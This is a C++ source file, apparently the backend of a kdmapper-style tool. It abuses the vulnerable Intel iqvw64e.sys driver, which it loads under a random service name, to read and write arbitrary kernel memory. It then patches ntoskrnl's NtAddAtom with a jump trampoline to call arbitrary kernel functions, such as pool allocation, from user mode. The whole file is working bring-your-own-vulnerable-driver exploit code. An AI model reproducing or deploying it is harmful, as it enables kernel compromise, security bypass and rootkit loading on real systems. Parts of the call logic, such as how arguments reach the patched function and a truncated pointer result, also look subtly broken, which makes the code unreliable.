#include "KdBackend.h"
#include "ServiceUtils.h"

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <Windows.h>

#include <cstring>
#include <psapi.h>

namespace dl
{
    namespace
    {
        constexpr ULONG32 kIqvIoctl = 0x80862007;

        constexpr ULONG32 kCaseMemCopy = 0x33;
        constexpr ULONG32 kCaseFill = 0x30;
        constexpr ULONG32 kCaseGetPhys = 0x25;
        constexpr ULONG32 kCaseMapIoSpace = 0x19;
        constexpr ULONG32 kCaseUnmapIoSpace = 0x1A;

        struct CopyMemoryBuffer
        {
            ULONG32 caseNumber;
            ULONG32 reserved;
            uint64_t source;
            uint64_t destination;
            uint64_t length;
        };

        struct FillMemoryBuffer
        {
            ULONG32 caseNumber;
            ULONG32 reserved;
            uint64_t destination;
            uint32_t value;
            uint32_t length1;
            uint64_t length2;
        };

        struct GetPhysAddressBuffer
        {
            ULONG32 caseNumber;
            ULONG32 reserved;
            uint64_t addressToTranslate;
            uint64_t returnPhysicalAddress;
        };

        struct MapIoSpaceBuffer
        {
            ULONG32 caseNumber;
            ULONG32 reserved;
            uint64_t physicalAddressToMap;
            uint32_t size;
            uint32_t reserved2;
            uint64_t returnVirtualAddress;
        };

        struct UnmapIoSpaceBuffer
        {
            ULONG32 caseNumber;
            ULONG32 reserved;
            uint64_t virtualAddress;
            uint32_t numberOfBytes;
            uint32_t reserved2;
        };

        struct PoolType
        {
            enum : uint32_t
            {
                NonPagedPool = 0,
                PagedPool = 1,
            };
        };
    }

    KdBackend::~KdBackend( )
    {
        Close( );
    }

    void KdBackend::Log( const char* line )
    {
        if ( log )
            log( line, logCtx );
    }

    bool KdBackend::Open( const std::string& sysPath, std::string& error )
    {
        std::string devicePath;
        std::string stagedPath;

        serviceName_ = ServiceUtils::RandomName( );

        if ( !ServiceUtils::BringUp( sysPath, serviceName_, devicePath, stagedPath ) )
        {
            error = "cannot bring up the iqvw64e service";
            return false;
        }

        stagedPath_ = stagedPath;
        ownedService_ = true;

        device_ = ::CreateFileA( "\\\\.\\Nal",
                                 GENERIC_READ | GENERIC_WRITE,
                                 0,
                                 nullptr,
                                 OPEN_EXISTING,
                                 FILE_ATTRIBUTE_NORMAL,
                                 nullptr );
        if ( device_ == INVALID_HANDLE_VALUE )
        {
            device_ = nullptr;
            error = "cannot open \\\\.\\Nal";
            ServiceUtils::TearDown( serviceName_, stagedPath_, true );
            ownedService_ = false;
            return false;
        }

        LPVOID modules[ 1024 ] = { };
        DWORD needed = 0;
        if ( ::EnumDeviceDrivers( modules, sizeof( modules ), &needed ) )
        {
            const int count = ( int ) ( needed / sizeof( LPVOID ) );
            for ( int i = 0; i < count; ++i )
            {
                char baseName[ 64 ] = { };
                if ( ::GetDeviceDriverBaseNameA( modules[ i ], baseName, sizeof( baseName ) ) )
                {
                    if ( _stricmp( baseName, "ntoskrnl.exe" ) == 0 )
                    {
                        ntoskrnlBase_ = ( uint64_t ) modules[ i ];
                        break;
                    }
                }
            }
        }

        if ( !ntoskrnlBase_ )
        {
            error = "cannot locate ntoskrnl";
            Close( );
            return false;
        }

        Log( "iqvw64e service up, Nal device open, ntoskrnl located" );
        return true;
    }

    void KdBackend::Close( )
    {
        if ( device_ )
        {
            ::CloseHandle( ( HANDLE ) device_ );
            device_ = nullptr;
        }

        if ( ownedService_ )
        {
            ServiceUtils::TearDown( serviceName_, stagedPath_, true );
            ownedService_ = false;
        }

        ntoskrnlBase_ = 0;
    }

    bool KdBackend::MemCopy( uint64_t destination, uint64_t source, uint64_t size )
    {
        if ( !destination || !source || !size )
            return false;

        CopyMemoryBuffer buf = { };
        buf.caseNumber = kCaseMemCopy;
        buf.source = source;
        buf.destination = destination;
        buf.length = size;

        DWORD returned = 0;
        return ::DeviceIoControl( ( HANDLE ) device_, kIqvIoctl,
                                  &buf, sizeof( buf ),
                                  nullptr, 0,
                                  &returned, nullptr ) != FALSE;
    }

    bool KdBackend::SetMemory( uint64_t address, uint32_t value, uint64_t size )
    {
        if ( !address || !size )
            return false;

        FillMemoryBuffer buf = { };
        buf.caseNumber = kCaseFill;
        buf.destination = address;
        buf.value = value;
        buf.length1 = ( uint32_t ) size;

        DWORD returned = 0;
        return ::DeviceIoControl( ( HANDLE ) device_, kIqvIoctl,
                                  &buf, sizeof( buf ),
                                  nullptr, 0,
                                  &returned, nullptr ) != FALSE;
    }

    bool KdBackend::GetPhysicalAddress( uint64_t address, uint64_t& outPhysical )
    {
        if ( !address )
            return false;

        GetPhysAddressBuffer buf = { };
        buf.caseNumber = kCaseGetPhys;
        buf.addressToTranslate = address;

        DWORD returned = 0;
        if ( !::DeviceIoControl( ( HANDLE ) device_, kIqvIoctl,
                                 &buf, sizeof( buf ),
                                 nullptr, 0,
                                 &returned, nullptr ) )
            return false;

        outPhysical = buf.returnPhysicalAddress;
        return true;
    }

    uint64_t KdBackend::MapIoSpace( uint64_t physicalAddress, uint32_t size )
    {
        if ( !physicalAddress || !size )
            return 0;

        MapIoSpaceBuffer buf = { };
        buf.caseNumber = kCaseMapIoSpace;
        buf.physicalAddressToMap = physicalAddress;
        buf.size = size;

        DWORD returned = 0;
        if ( !::DeviceIoControl( ( HANDLE ) device_, kIqvIoctl,
                                 &buf, sizeof( buf ),
                                 nullptr, 0,
                                 &returned, nullptr ) )
            return 0;

        return buf.returnVirtualAddress;
    }

    bool KdBackend::UnmapIoSpace( uint64_t address, uint32_t size )
    {
        if ( !address || !size )
            return false;

        UnmapIoSpaceBuffer buf = { };
        buf.caseNumber = kCaseUnmapIoSpace;
        buf.virtualAddress = address;
        buf.numberOfBytes = size;

        DWORD returned = 0;
        return ::DeviceIoControl( ( HANDLE ) device_, kIqvIoctl,
                                  &buf, sizeof( buf ),
                                  nullptr, 0,
                                  &returned, nullptr ) != FALSE;
    }

    bool KdBackend::ReadMemory( uint64_t address, void* buffer, uint64_t size )
    {
        return MemCopy( ( uint64_t ) buffer, address, size );
    }

    bool KdBackend::WriteMemory( uint64_t address, const void* buffer, uint64_t size )
    {
        return MemCopy( address, ( uint64_t ) buffer, size );
    }

    bool KdBackend::WriteToReadOnlyMemory( uint64_t address, const void* buffer, uint32_t size )
    {
        if ( !address || !buffer || !size )
            return false;

        uint64_t phys = 0;
        if ( !GetPhysicalAddress( address, phys ) )
            return false;

        uint64_t mapped = MapIoSpace( phys & ~0xFFFULL, size + 0x1000 );
        if ( !mapped )
            return false;

        const uint64_t offset = address & 0xFFF;
        bool ok = MemCopy( mapped + offset, ( uint64_t ) buffer, size );

        UnmapIoSpace( mapped, size + 0x1000 );
        return ok;
    }

    uint64_t KdBackend::GetKernelModuleExport( uint64_t moduleBase, const std::string& functionName )
    {
        if ( !moduleBase || functionName.empty( ) )
            return 0;

        IMAGE_DOS_HEADER dos = { };
        if ( !ReadMemory( moduleBase, &dos, sizeof( dos ) ) )
            return 0;

        if ( dos.e_magic != IMAGE_DOS_SIGNATURE )
            return 0;

        const uint64_t ntHeadersAddr = moduleBase + dos.e_lfanew;
        IMAGE_NT_HEADERS64 nt = { };
        if ( !ReadMemory( ntHeadersAddr, &nt, sizeof( nt ) ) )
            return 0;

        if ( nt.Signature != IMAGE_NT_SIGNATURE )
            return 0;

        const uint32_t exportRva = nt.OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress;
        if ( !exportRva )
            return 0;

        IMAGE_EXPORT_DIRECTORY exports = { };
        if ( !ReadMemory( moduleBase + exportRva, &exports, sizeof( exports ) ) )
            return 0;

        const uint64_t namesAddr = moduleBase + exports.AddressOfNames;
        const uint64_t ordinalsAddr = moduleBase + exports.AddressOfNameOrdinals;
        const uint64_t functionsAddr = moduleBase + exports.AddressOfFunctions;

        for ( uint32_t i = 0; i < exports.NumberOfNames; ++i )
        {
            uint32_t nameRva = 0;
            if ( !ReadMemory( namesAddr + sizeof( uint32_t ) * i, &nameRva, sizeof( nameRva ) ) )
                return 0;

            char name[ 128 ] = { };
            if ( !ReadMemory( moduleBase + nameRva, name, sizeof( name ) - 1 ) )
                continue;

            if ( strcmp( name, functionName.c_str( ) ) == 0 )
            {
                uint16_t ordinal = 0;
                if ( !ReadMemory( ordinalsAddr + sizeof( uint16_t ) * i, &ordinal, sizeof( ordinal ) ) )
                    return 0;

                uint32_t functionRva = 0;
                if ( !ReadMemory( functionsAddr + sizeof( uint32_t ) * ordinal, &functionRva, sizeof( functionRva ) ) )
                    return 0;

                return moduleBase + functionRva;
            }
        }

        return 0;
    }

    bool KdBackend::CallKernelFunction( long* outResult,
                                        uint64_t kernelFunction,
                                        uint64_t a1,
                                        uint64_t a2 )
    {
        if ( !kernelFunction )
            return false;

        HMODULE ntdll = ::GetModuleHandleA( "ntdll.dll" );
        if ( !ntdll )
            return false;

        const auto ntAddAtomUser = ( void* ( __stdcall* )( const void*, uint32_t, void* ) )
            ::GetProcAddress( ntdll, "NtAddAtom" );
        if ( !ntAddAtomUser )
            return false;

        const uint64_t ntAddAtomKernel = GetKernelModuleExport( ntoskrnlBase_, "NtAddAtom" );
        if ( !ntAddAtomKernel )
            return false;

        uint8_t inject[ ] =
        {
            0x48, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0xFF, 0xE0
        };
        uint8_t original[ sizeof( inject ) ] = { };
        memcpy( inject + 2, &kernelFunction, sizeof( kernelFunction ) );

        if ( !ReadMemory( ntAddAtomKernel, original, sizeof( original ) ) )
            return false;

        if ( original[ 0 ] == inject[ 0 ] && original[ 1 ] == inject[ 1 ] &&
             original[ 10 ] == inject[ 10 ] && original[ 11 ] == inject[ 11 ] )
        {
            Log( "NtAddAtom already patched" );
            return false;
        }

        if ( !WriteToReadOnlyMemory( ntAddAtomKernel, inject, sizeof( inject ) ) )
            return false;

        uint32_t atom = 0;
        struct
        {
            uint64_t a;
            uint64_t b;
        } args = { a1, a2 };

        ntAddAtomUser( &args, sizeof( args ), &atom );

        const bool restored = WriteToReadOnlyMemory( ntAddAtomKernel, original, sizeof( original ) );

        if ( outResult )
            *outResult = ( long ) atom;

        return restored;
    }

    uint64_t KdBackend::AllocatePool( uint32_t poolType, uint64_t size )
    {
        const uint64_t exAllocatePoolWithTag =
            GetKernelModuleExport( ntoskrnlBase_, "ExAllocatePoolWithTag" );
        if ( !exAllocatePoolWithTag )
            return 0;

        long result = 0;
        if ( !CallKernelFunction( &result, exAllocatePoolWithTag,
                                  ( ( uint64_t ) poolType << 32 ) | 'KdMp', size ) )
            return 0;

        return ( uint64_t ) result;
    }

    bool KdBackend::FreePool( uint64_t address )
    {
        const uint64_t exFreePoolWithTag =
            GetKernelModuleExport( ntoskrnlBase_, "ExFreePoolWithTag" );
        if ( !exFreePoolWithTag )
            return false;

        long result = 0;
        return CallKernelFunction( &result, exFreePoolWithTag, address, 'KdMp' );
    }
}
